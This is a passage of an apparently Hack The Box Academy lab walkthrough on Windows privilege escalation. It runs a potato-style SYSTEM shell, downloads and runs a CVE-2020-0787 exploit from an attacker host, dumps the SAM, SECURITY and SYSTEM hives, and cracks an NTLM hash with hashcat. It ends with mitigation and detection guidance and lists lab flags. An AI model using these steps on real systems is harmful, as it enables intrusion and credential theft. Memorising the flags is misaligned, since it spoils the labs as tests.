[img: Figure 115.2 — Lab execution and output verification (Page 115)]
Figure 115.2 — Lab execution and output verification (Page 115)

[img: Figure 115.3 — Lab execution and output verification (Page 115)]
Figure 115.3 — Lab execution and output verification (Page 115)

[img: Figure 115.4 — Lab execution and output verification (Page 115)]
Figure 115.4 — Lab execution and output verification (Page 115)

Now our shell is powershell, we confirm with ‘whomi’ that we are ‘SYSTEM’,
And we run:
C:\Users\Administrator\Desktop\flag.txt

Now, why the ‘{7A6D9C0A-1E7A-41B6-82B4-C3F7A27BA381}’? it is what is
known as ‘CLSID’.
CLSID (Class Identifier) is a globally unique identifier that identifies a COM
(Component Object Model) class object. In the Windows operating system,
CLSIDs are used to uniquely identify software components, allowing them to be
referenced and instantiated within applications.

If we look for that CLSID in the github link:

We will notice our CLSID is associated with ‘wpnservice’ - Windows Push
Notification Service, which is exploitable by ‘JuicyPotato’ and
‘SeImpersonatePrivilege’.
‘PrintSpoofer’ does not supports the use of CLSIDs, this is why unlike last time,
it would not have worked here.
Note – all of the CLSID I checked which their user column says ‘NT
AUTHORITY\SYSTEM’ – work. but it does NOT necessarily guarantee that ALL of
them works. So in theory as long the column ‘user’ is SYSTEM, the CLSID should
work

[img: Figure 116.1 — Lab execution and output verification (Page 116)]
Figure 116.1 — Lab execution and output verification (Page 116)

[img: Figure 116.2 — Lab execution and output verification (Page 116)]
Figure 116.2 — Lab execution and output verification (Page 116)

Lab Question (Page 117): After escalating privileges, locate a file named confidential.txt. Submit the contents of this file.

Flag / Answer: `5e5a7dafa79d923de3340e146318c31a`

#### Technical Methodology & Exploit Execution:

on the SYSTEM reverse PowerShell – we run the search command:

```
1
Get-ChildItem -Path C:\ -Filter "confidential.txt" -Recurse -Force -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName
```

In the output there will be several results, in the music folder, but all of them
are effectively the same file – that is because windows considers them as
symbolic links of each other:

Let’s cat randomly one of the files (doesn’t matter which one) – as they are the
same file and will all give the same content:

```
1
cat C:\Users\Administrator\Music\confidential.txt
```

*Do remember that if the path you take contains spaces, you need to wrap it
with quotation marks. *

**further explanation about the multiple results for the same file:

**

[img: Figure 117.1 — Lab execution and output verification (Page 117)]
Figure 117.1 — Lab execution and output verification (Page 117)

[img: Figure 117.2 — Lab execution and output verification (Page 117)]
Figure 117.2 — Lab execution and output verification (Page 117)

[img: Figure 117.3 — Lab execution and output verification (Page 117)]
Figure 117.3 — Lab execution and output verification (Page 117)

### Capstone: Skills Assessment

Lab Question (Page 118): Find left behind cleartext credentials for the iamtheadministrator domain admin account.

Flag / Answer: `Inl@n3fr3ight_sup3rAdm1n!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target machine with the provided ‘htb-
student’ credentials.
Let’s start by searching the machine for any file which contains the word
‘iamtheadministrator’ in it. We will use the command:

```
1
2
3
Get-ChildItem -Path C:\ -Recurse -ErrorAction SilentlyContinue -Force | Select-String -Pattern "iamtheadministrator" -ErrorAction SilentlyContinue |

Select-Object -ExpandProperty Path -Unique
```

The command will display all full path of the files in which the word
‘iamtheadministrator’ appears at least once in its content:

The first result is the powershell commands history (which of course will be
there as we enter the keyword in the command itself) – ignore it.
The result that we are looking for is ‘C:\Windows\Panther\unattend.xml’
Let’s

```
1
cat C:\Windows\Panther\unattend.xml
```

and see what we have:

[img: Figure 118.1 — Lab execution and output verification (Page 118)]
Figure 118.1 — Lab execution and output verification (Page 118)

[img: Figure 118.2 — Lab execution and output verification (Page 118)]
Figure 118.2 — Lab execution and output verification (Page 118)

Lab Question (Page 119): Escalate privileges to SYSTEM and submit the contents of the flag.txt file on the Administrator Desktop

Flag / Answer: `el3vatEd_1nstall$_v3ry_r1sky`

#### Technical Methodology & Exploit Execution:

first let’s check our build version with the command:
[environment]::OSVersion.Version
The build is 18363:

[img: Figure 119.1 — Lab execution and output verification (Page 119)]
Figure 119.1 — Lab execution and output verification (Page 119)

[img: Figure 119.2 — Lab execution and output verification (Page 119)]
Figure 119.2 — Lab execution and output verification (Page 119)

It is more advanced than what we had in prior sections, so whatever worked
there might not work here.
After ruling our some credentials obtaining, vulnerable service and etc and etc,
I’ve checked some CVE’s that might be applicable for built 18363, also known
as Windows 10 – sub-version 1909.
The CVE we will be using is CVE-2020-0787 – it based on Windows Background
Intelligent Transfer Service (BITS) improperly handles symbolic links.
its exploit can be downloaded from here, let’s download it to the target
machine:

And save it in our user’s home directory, and confirm download to the pwnbox
attacking machine:

Time to get the executable to the target’s machine:
Before we initiate a server, we will create ‘C:\Tools’ on the target machine, and
open powershell there (we do not have built in tools in this target machine):

```
1
mkdir C:\Tools
```

```
1
cd C:\Tools
```

when we created ‘C:\Tools’, and established our powershell there – let’s get the
executable:

[img: Figure 120.1 — Lab execution and output verification (Page 120)]
Figure 120.1 — Lab execution and output verification (Page 120)

[img: Figure 120.2 — Lab execution and output verification (Page 120)]
Figure 120.2 — Lab execution and output verification (Page 120)

[img: Figure 120.3 — Lab execution and output verification (Page 120)]
Figure 120.3 — Lab execution and output verification (Page 120)

```
1
python -m http.server 8080
```

```
1
2
iwr -uri
http://10.10.15.241:8080/BitsArbitraryFileMoveExploit.exe -outfile BitsArbitraryFileMoveExploit.exe
```

confirm download on target’s machine:

And we run the exploit:
.\BitsArbitraryFileMoveExploit.exe

When exploited – and system cmd will be launched, let’s run ‘whoami’ to
confirm:

We are system. Let’s get the flag from the Administrator’s Desktop:

```
1
type C:\Users\Administrator\Desktop\flag.txt
```

[img: Figure 121.1 — Lab execution and output verification (Page 121)]
Figure 121.1 — Lab execution and output verification (Page 121)

[img: Figure 121.2 — Lab execution and output verification (Page 121)]
Figure 121.2 — Lab execution and output verification (Page 121)

[img: Figure 121.3 — Lab execution and output verification (Page 121)]
Figure 121.3 — Lab execution and output verification (Page 121)

[img: Figure 121.4 — Lab execution and output verification (Page 121)]
Figure 121.4 — Lab execution and output verification (Page 121)

Lab Question (Page 122): There is 1 disabled local admin user on this system with a weak password that may be used to access other systems in the network and is worth reporting to the client. After escalating privileges retrieve the NTLM hash for this user and crack it offline. Submit the cleartext password for this account.

Flag / Answer: `password1`

#### Technical Methodology & Exploit Execution:

first let’s upgrade our SYSTEM cmd to powershell (by entering
‘powershell’:

Then we run:

```
1
Get-LocalUser
```

To get the list of users on the machine, including their ‘Enabled’ status:

And we also run:

```
1
net localgroup Administrators
```

to get users who belong to the localgroup ‘Administrator’ and therefore they
are local admins:

[img: Figure 122.1 — Lab execution and output verification (Page 122)]
Figure 122.1 — Lab execution and output verification (Page 122)

[img: Figure 122.2 — Lab execution and output verification (Page 122)]
Figure 122.2 — Lab execution and output verification (Page 122)

[img: Figure 122.3 — Lab execution and output verification (Page 122)]
Figure 122.3 — Lab execution and output verification (Page 122)

The only disabled user who is a local admin is ‘aksadmin’ – that is our target.
Ok now that we know our target user – we need to obtain the files: SAM,
SYSTEM, SECURITY , required for password extraction from
‘C:\Windows\system32\config’ – however this time we do not take a backup
version of them from somewhere arbitrary but the files themselves straight
from the source, so uploading the files directly from the source to the server
will not work, neither directly coping them to another folder.
We will be blocked because those files are constantly used by the operating
system, and we will get the error:

*or similar errors to this. *
We need to find another way to extract those files from
‘C:\Windows\system32\config’ – we will get them from the registry:

```
1
2
3
reg save HKLM\SAM C:\Tools\SAM
reg save HKLM\SECURITY C:\Tools\SECURITY
reg save HKLM\SYSEM C:\Tools\SYSTEM
```

however when attempting to run the commands from the SYSTEM shell:

So we will add ourselves (htb-student) to the Administrator group, re-log, and
open powershell as administrators.

```
1
net localgroup administrators htb-student /add
```

[img: Figure 123.1 — Lab execution and output verification (Page 123)]
Figure 123.1 — Lab execution and output verification (Page 123)

[img: Figure 123.2 — Lab execution and output verification (Page 123)]
Figure 123.2 — Lab execution and output verification (Page 123)

[img: Figure 123.3 — Lab execution and output verification (Page 123)]
Figure 123.3 — Lab execution and output verification (Page 123)

Ok now when we run

```
1
net localgroup Administrators
```

our user should be on the list:

Here it is.
Now we will restart the machine with
shutdown /l
and after the restart and re-login to our user - we can open powershell on
administrator:

Now, let’s try to rerun the commands:

```
1
2
3
reg save HKLM\SAM C:\Tools\SAM
reg save HKLM\SECURITY C:\Tools\SECURITY
reg save HKLM\SYSTEM C:\Tools\SYSTEM
```

[img: Figure 124.1 — Lab execution and output verification (Page 124)]
Figure 124.1 — Lab execution and output verification (Page 124)

[img: Figure 124.2 — Lab execution and output verification (Page 124)]
Figure 124.2 — Lab execution and output verification (Page 124)

[img: Figure 124.3 — Lab execution and output verification (Page 124)]
Figure 124.3 — Lab execution and output verification (Page 124)

[img: Figure 125.1 — Lab execution and output verification (Page 125)]
Figure 125.1 — Lab execution and output verification (Page 125)

```
1
python server.py
```

and for upload, on the target machine we run the powershell upload script 3
times replacing the `<target-file>` with SAM,SYSTEM,SECURITY .

Let’s confirm upload to the attacking pwnbox for offline cracking:

Ok all the necessary files are in the pwnbox – let’s extract the login dump with
‘secretsdump’ tool:

```
1
secretsdump.py -system SYSTEM -security SECURITY -sam SAM
```

local

And we got the login dump, including our target user – ‘wksadmin’ NTLM hash
Let’s enter the hash to ‘hash.txt’ file:

```
1
touch hash.txt
```

```
1
echo 5835048ce94ad0564e29a924a03510ef > hash.txt
```

[img: Figure 126.1 — Lab execution and output verification (Page 126)]
Figure 126.1 — Lab execution and output verification (Page 126)

[img: Figure 126.2 — Lab execution and output verification (Page 126)]
Figure 126.2 — Lab execution and output verification (Page 126)

[img: Figure 126.3 — Lab execution and output verification (Page 126)]
Figure 126.3 — Lab execution and output verification (Page 126)

#### Technical Methodology & Exploit Execution:

```
1
hashcat -m 1000 hash.txt rockyou.txt
```

(-m 1000 is for NTLM hashes):

*
*

We got the password!

[img: Figure 127.1 — Lab execution and output verification (Page 127)]
Figure 127.1 — Lab execution and output verification (Page 127)

[img: Figure 127.2 — Lab execution and output verification (Page 127)]
Figure 127.2 — Lab execution and output verification (Page 127)

[img: Figure 127.3 — Lab execution and output verification (Page 127)]
Figure 127.3 — Lab execution and output verification (Page 127)

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1548.002, T1543.003, T1134, T1053.005 |

| Common Weakness Enumerations | CWE-269, CWE-428, CWE-732 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1548.002 | Bypass User Account Control | Privilege Escalation | Abusing auto-elevating Windows binaries and registry hijacks |

| T1543.003 | Create or Modify System Process: Windows Service | Privilege Escalation | Unquoted service paths and weak service permissions |

| T1134 | Access Token Manipulation | Privilege Escalation | Potato exploits abusing SeImpersonatePrivilege or SeAssignPrimaryToken |

| T1053.005 | Scheduled Task/Job: Scheduled Task | Privilege Escalation | Modifying binaries executed by SYSTEM scheduled tasks |

### Identified Common Weakness Enumerations (CWE)

- [CWE-269 : Improper Privilege Management](https://cwe.mitre.org/data/definitions/269.html)

- [CWE-428 : Unquoted Search Path or Element](https://cwe.mitre.org/data/definitions/428.html)

- [CWE-732 : Incorrect Permission Assignment for Critical Resource](https://cwe.mitre.org/data/definitions/732.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Sysmon Event ID 1: Monitor anomalous child processes spawned by service binaries running as `NT AUTHORITY\SYSTEM`.

- Sysmon Event ID 12 / 13: Monitor registry key changes under `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` or UAC registry keys.

- Audit service file permissions and ensure non-admin accounts do not have write access to service binaries or directories.

## Authoritative References & Recommended Reading

- [HTB Academy: Windows Privilege Escalation](https://academy.hackthebox.com/module/67) — Official Hack The Box curriculum track

- [LOLBAS Project: Living Off The Land Binaries and Scripts](https://lolbas-project.github.io/) — Complete repository of built-in Windows privilege abuse tools

- [HackTricks: Windows Local Privilege Escalation](https://book.hacktricks.wiki/windows-hardening/windows-local-privilege-escalation) — Methodical Windows exploitation checklist

- [PayloadsAllTheThings: Windows Privilege Escalation](https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/windows-privilege-escalation/) — Practical commands and scripts

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 20 - Server-side Attacks - Full Solutions
Next in series → HTB Labs: Part 22 - Pivoting, Tunneling, and Port Forwarding - Full Solutions
